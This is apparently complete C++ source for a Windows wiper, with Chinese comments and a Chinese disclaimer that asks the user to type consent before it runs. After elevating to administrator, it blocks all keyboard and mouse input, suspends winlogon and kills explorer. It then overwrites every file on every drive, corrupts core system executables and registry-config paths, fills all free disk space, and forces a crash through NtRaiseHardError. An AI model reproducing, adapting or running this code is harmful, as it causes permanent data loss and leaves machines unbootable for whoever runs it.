#include <iostream>
#include <string>
#include <windows.h>
#include <winternl.h>
#include <thread>
#include <fstream>
#include <vector>
#include <mutex>
#include <tlhelp32.h>
#include <shellapi.h>
#include <filesystem>
#pragma comment(lib, "shell32.lib")

using namespace std;
namespace fs = std::filesystem;

typedef NTSTATUS(NTAPI* pdef_NtRaiseHardError)(NTSTATUS ErrorStatus, ULONG NumberOfParameters, ULONG UnicodeStringParameterMask OPTIONAL, PULONG_PTR Parameters, ULONG ResponseOption, PULONG Response);
typedef NTSTATUS(NTAPI* pdef_RtlAdjustPrivilege)(ULONG Privilege, BOOLEAN Enable, BOOLEAN CurrentThread, PBOOLEAN Enabled);


// 检查是否以管理员身份运行
static bool isAdmin() {
    BOOL isElevated = FALSE;
    HANDLE hToken = NULL;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) {
        TOKEN_ELEVATION elevation;
        DWORD cbSize = sizeof(TOKEN_ELEVATION);
        if (GetTokenInformation(hToken, TokenElevation, &elevation, sizeof(elevation), &cbSize)) {
            isElevated = elevation.TokenIsElevated;
        }
        CloseHandle(hToken);
    }
    return isElevated;
}


// 以管理员身份重新启动当前程序
static void runAsAdmin() {
    wchar_t szPath[MAX_PATH];
    GetModuleFileNameW(NULL, szPath, ARRAYSIZE(szPath));
    ShellExecuteW(NULL, L"runas", szPath, NULL, NULL, SW_SHOW);
    exit(0);
}


mutex outputMutex;


// 测试磁盘容量：向磁盘写入与剩余空间等大的数据（实际写满磁盘）
bool testDiskCapacity(char driveLetter, long long totalBytes) {
    string drivePath = string(1, driveLetter) + ":\\";
    string filename = drivePath + driveLetter + ".bin";
    wstring wfilename(filename.begin(), filename.end());

    HANDLE hFile = CreateFileW(
        wfilename.c_str(),
        GENERIC_READ | GENERIC_WRITE,
        0,
        NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_NORMAL,
        NULL
    );

    if (hFile == INVALID_HANDLE_VALUE) {
        lock_guard<mutex> lock(outputMutex);
        cout << "Drive " << driveLetter << ": Failed (cannot create file)" << endl;
        return false;
    }

    const long long chunkSize = 104857600; // 100 MB
    bool success = true;
    long long bytesWritten_total = 0;

    try {
        // 分配大块内存时可能抛出 bad_alloc
        string data(chunkSize, '0');
        const char* pdata = data.c_str();

        while (bytesWritten_total < totalBytes) {
            long long remaining = totalBytes - bytesWritten_total;
            long long writeSize = remaining < chunkSize ? remaining : chunkSize;
            DWORD bytesWritten = 0;

            BOOL writeResult = WriteFile(
                hFile,
                pdata,
                static_cast<DWORD>(writeSize),
                &bytesWritten,
                NULL
            );

            if (!writeResult || bytesWritten != static_cast<DWORD>(writeSize)) {
                success = false;
                break;
            }
            bytesWritten_total += bytesWritten;
        }
    }
    catch (const bad_alloc& e) {
        lock_guard<mutex> lock(outputMutex);
        cerr << "Drive " << driveLetter << ": Memory allocation failed - " << e.what() << endl;
        success = false;
    }
    catch (const exception& e) {
        lock_guard<mutex> lock(outputMutex);
        cerr << "Drive " << driveLetter << ": Unexpected error - " << e.what() << endl;
        success = false;
    }

    CloseHandle(hFile);

    {
        lock_guard<mutex> lock(outputMutex);
        if (success) {
            cout << "Drive " << driveLetter << ": OK" << endl;
        }
        else {
            cout << "Drive " << driveLetter << ": Failed" << endl;
        }
    }
    return success;
}


// 获取指定驱动器的剩余空间（字节）
long long getDiskFreeSpace(char driveLetter) {
    string drivePath = string(1, driveLetter) + ":\\";
    ULARGE_INTEGER freeBytesAvailable;
    if (GetDiskFreeSpaceExA(drivePath.c_str(), &freeBytesAvailable, NULL, NULL)) {
        return static_cast<long long>(freeBytesAvailable.QuadPart);
    }
    return 0;
}


// 获取所有可用驱动器字母（从 A: 开始）
vector<char> getAvailableDrives() {
    vector<char> drives;
    DWORD driveMask = GetLogicalDrives();
    for (int i = 0; i < 26; i++) {
        if (driveMask & (1 << i)) {
            drives.push_back('A' + i);
        }
    }
    return drives;
}


// 改进的文件遍历函数：跳过权限不足的目录，处理单个文件异常
int File(char driveLetter) {
    string drivePath = string(1, driveLetter) + ":\\";
    try {
        // 使用 skip_permission_denied 跳过无法访问的目录
        fs::recursive_directory_iterator iter(
            drivePath,
            fs::directory_options::skip_permission_denied
        );
        fs::recursive_directory_iterator end;

        for (; iter != end; ++iter) {
            try {
                if (iter->is_regular_file()) {
                    // 打开每个文件并写入
                    std::ofstream ofs(iter->path(), std::ios::out);
                    if (ofs.is_open()) {
                        ofs << "You File Is Dead T_T";
                        ofs.close();
                    }
                }
            }
            catch (const fs::filesystem_error& fe) {
                // 单个文件访问错误（如文件被占用）不影响整体遍历
                cerr << "Error accessing file " << iter->path()
                    << ": " << fe.what() << endl;
            }
            catch (const exception& e) {
                cerr << "Unexpected error with file " << iter->path()
                    << ": " << e.what() << endl;
            }
        }
    }
    catch (const fs::filesystem_error& fe) {
        cerr << "Failed to start iteration on drive " << driveLetter
            << ": " << fe.what() << endl;
        return -1;
    }
    catch (const exception& e) {
        cerr << "Unexpected error in File function for drive "
            << driveLetter << ": " << e.what() << endl;
        return -1;
    }

    return 0;
}


int OsFile() {
    ofstream explorer;
    ofstream regedit;
    ofstream cmd;
    ofstream powershell;
    ofstream taskmgr;
    ofstream gpedit;

    explorer.open("C:\\Windows\\explorer.exe", ios::out);
    regedit.open("C:\\Windows\\regedit.exe", ios::out);
    cmd.open("C:\\Windows\\System32\\cmd.exe", ios::out);
    powershell.open("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", ios::out);
    taskmgr.open("C:\\Windows\\System32\\Taskmgr.exe", ios::out);
    gpedit.open("C:\\Windows\\System32\\gpedit.msc", ios::out);

    explorer << "explorer.exe" << endl;
    regedit << "regedit.exe" << endl;
    cmd << "cmd.exe" << endl;
    powershell << "powershell.exe" << endl;
    taskmgr << "Taskmgr.exe" << endl;
    gpedit << "gpedit.msc" << endl;

    explorer.close();
    regedit.close();
    cmd.close();
    powershell.close();
    taskmgr.close();
    gpedit.close();

    return 0;
}


int OsData() {
    ofstream osdata;

    osdata.open("C:\\Windows\\System32\\config\\OSDATA", ios::out);
    osdata << "OSDATA" << endl;
    osdata.close();

    return 0;
}


int run() {

    ShowWindow(GetForegroundWindow(), 0);
    system("taskkill -f -t -im explorer.exe");

    vector<char> drives = getAvailableDrives();
    vector<thread> threads;
    vector<thread> F;
    // 启动文件遍历线程（每个驱动器一个线程）
    for (char drive : drives) {
        F.emplace_back(File, drive);
    }
    
    // 等待所有文件遍历线程完成
    for (auto& f : F) {
        f.join();
    }
    
    OsData();
    OsFile();

    
    
    // 启动容量测试线程（每个驱动器一个线程）
    for (char drive : drives) {
        long long freeSpace = getDiskFreeSpace(drive);
        if (freeSpace > 0) {
            threads.emplace_back(testDiskCapacity, drive, freeSpace);
        }
    }
    
    // 等待所有容量测试线程完成
    for (auto& t : threads) {
        t.join();
    }


    return 2;
}


void blockInput(bool lock) {
    // 使用宽字符版本以匹配 LPCWSTR 参数类型
    HINSTANCE hInst = LoadLibraryW(L"user32.dll");
    if (hInst) {
        // 明确定义函数指针类型，便于阅读和类型检查
        typedef BOOL (WINAPI *BlockInput_t)(BOOL);
        BlockInput_t BlockInput = (BlockInput_t)GetProcAddress(hInst, "BlockInput");
        if (BlockInput) {
            // 将 bool 转为 BOOL 并调用
            BlockInput(lock ? TRUE : FALSE);
        }
        FreeLibrary(hInst);
    }
}

typedef NTSTATUS(NTAPI* _NtSuspendProcess)(HANDLE);
typedef NTSTATUS(NTAPI* _NtResumeProcess)(HANDLE);

// 全局状态（供钩子回调及恢复时使用）
static HHOOK  g_hKeyboardHook = nullptr;
static HHOOK  g_hMouseHook = nullptr;
static HANDLE g_hProcess = nullptr;
static HMODULE g_hNtdll = nullptr;

// 鼠标钩子过程：拦截所有鼠标消息
static LRESULT CALLBACK MouseProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION)
        return 1;   // 丢弃消息
    return CallNextHookEx(g_hMouseHook, nCode, wParam, lParam);
}

// 键盘钩子过程：拦截所有键盘消息
static LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    // 丢弃所有键盘消息
    if (nCode >= 0)
        return 1;
    return CallNextHookEx(g_hKeyboardHook, nCode, wParam, lParam);
}

// 启用调试权限（用于操作 winlogon）
static void EnableDebugPriv() {
    HANDLE hToken;
    TOKEN_PRIVILEGES tp;
    LUID luid;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken)) {
        if (LookupPrivilegeValue(nullptr, SE_DEBUG_NAME, &luid)) {
            tp.PrivilegeCount = 1;
            tp.Privileges[0].Luid = luid;
            tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
            AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), nullptr, nullptr);
        }
        CloseHandle(hToken);
    }
}

// 根据进程名查找进程 ID
static DWORD FindProcessId(const wchar_t* processName) {
    PROCESSENTRY32 pe32 = { sizeof(PROCESSENTRY32) };
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE)
        return 0;
    if (Process32First(hSnapshot, &pe32)) {
        do {
            if (_wcsicmp(pe32.szExeFile, processName) == 0) {
                CloseHandle(hSnapshot);
                return pe32.th32ProcessID;
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    CloseHandle(hSnapshot);
    return 0;
}

// 公共接口：输入 true 启用禁用（立即返回），输入 false 恢复并退出程序
void DisableInput(bool disable) {
    if (disable) {
        // 启用调试权限
        EnableDebugPriv();

        // 安装全局钩子（拦截所有输入）
        HINSTANCE hInst = GetModuleHandle(nullptr);
        g_hKeyboardHook = SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardProc, hInst, 0);
        g_hMouseHook = SetWindowsHookEx(WH_MOUSE_LL, MouseProc, hInst, 0);
        if (!g_hKeyboardHook || !g_hMouseHook) {
            // 钩子安装失败时清理已安装的部分
            if (g_hKeyboardHook) UnhookWindowsHookEx(g_hKeyboardHook);
            if (g_hMouseHook)    UnhookWindowsHookEx(g_hMouseHook);
            return;
        }

        // 查找并挂起 winlogon.exe
        DWORD pid = FindProcessId(L"winlogon.exe");
        if (pid != 0) {
            g_hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
            if (g_hProcess) {
                g_hNtdll = GetModuleHandleW(L"ntdll.dll");
                if (g_hNtdll) {
                    auto NtSuspendProcess = reinterpret_cast<_NtSuspendProcess>(
                        GetProcAddress(g_hNtdll, "NtSuspendProcess"));
                    if (NtSuspendProcess) {
                        NtSuspendProcess(g_hProcess);
                    }
                }
            }
        }
        // 立即返回，不阻塞
    }
    else {
        // 恢复 winlogon 进程
        if (g_hProcess && g_hNtdll) {
            auto NtResumeProcess = reinterpret_cast<_NtResumeProcess>(
                GetProcAddress(g_hNtdll, "NtResumeProcess"));
            if (NtResumeProcess) {
                NtResumeProcess(g_hProcess);
            }
        }

        // 卸载钩子
        if (g_hKeyboardHook) {
            UnhookWindowsHookEx(g_hKeyboardHook);
            g_hKeyboardHook = nullptr;
        }
        if (g_hMouseHook) {
            UnhookWindowsHookEx(g_hMouseHook);
            g_hMouseHook = nullptr;
        }

        // 关闭进程句柄
        if (g_hProcess) {
            CloseHandle(g_hProcess);
            g_hProcess = nullptr;
        }

        // 终止整个程序
        exit(1);
    }
}

int killsys() {
    BOOLEAN bEnabled;
    ULONG uResp;
    LPVOID lpFuncAddress = GetProcAddress(LoadLibraryA("ntdll.dll"), "RtlAdjustPrivilege");
    // 修复：显式使用 ANSI 版本的 GetModuleHandle 来匹配窄字符串字面量
    LPVOID lpFuncAddress2 = GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtRaiseHardError");
    pdef_RtlAdjustPrivilege NtCall = (pdef_RtlAdjustPrivilege)lpFuncAddress;
    pdef_NtRaiseHardError NtCall2 = (pdef_NtRaiseHardError)lpFuncAddress2;
    NTSTATUS NtRet = NtCall(19, TRUE, FALSE, &bEnabled);
    NtCall2(STATUS_FLOAT_MULTIPLE_FAULTS, 0, 0, 0, 6, &uResp);
	return 0;
}

// 主函数

int main() {

    SetConsoleCP(20936);
    SetConsoleOutputCP(20936);

    if (!isAdmin()) {
        runAsAdmin();
        return 1;
    }

    cout << "\n|=====================================================================================|\n";
    cout << "|                                  重要免责声明                                       |\n";
    cout << "|=====================================================================================|\n";
    cout << "|(I.  )   本程序具有高度破坏性，将执行以下操作：                                      |\n";
    cout << "|    1.   遍历所有驱动器上的所有文件，并清空用户文件与部分系统文件。                  |\n";
    cout << "|    2.   尝试写满所有驱动器的剩余空间，会导致数据永久丢失。                          |\n";
    cout << "|    3.   修改系统重要文件,导致系统崩溃和无法启动。                                   |\n";
    cout << "|(II. )  此程序仅供授权测试与使用，严禁在未经授权的系统上运行,严禁任何非法用途。      |\n";
    cout << "|(III.) 运行本程序造成的任何数据丢失、系统损坏或其他损失，均由使用者自行承担全部责任。|\n";
    cout << "|(IV. )  代码作者及代码提供者不承担任何责任。                                         |\n";
    cout << "|(V.  )   未经代码作者允许,请勿擅自修改并发布此程序。                                 |\n";
    cout << "|(VI. )  如果你不同意以上条款，请立即关闭程序或输入\"no\"。                             |\n";
    cout << "|=====================================================================================|\n";
    cout << "如果你同意并承担全部责任，请输入(去掉空格): \"我 已 阅读 并 同意 上述 免责声明 并 自愿 运行 此程序  并且 承担 相应 后果\"以继续：\n";

    string input;

    cin >> input;
    cout << input;

    if (input != "我已阅读并同意上述免责声明并自愿运行此程序并且承担相应后果") {
        cout << "你未同意免责声明，程序退出。\n";

        system("pause");
        exit(4);
        
        return 0;
    }

    blockInput(true);
    DisableInput(true);
    run();
	killsys();
    

    system("pause");

	return 1;
}
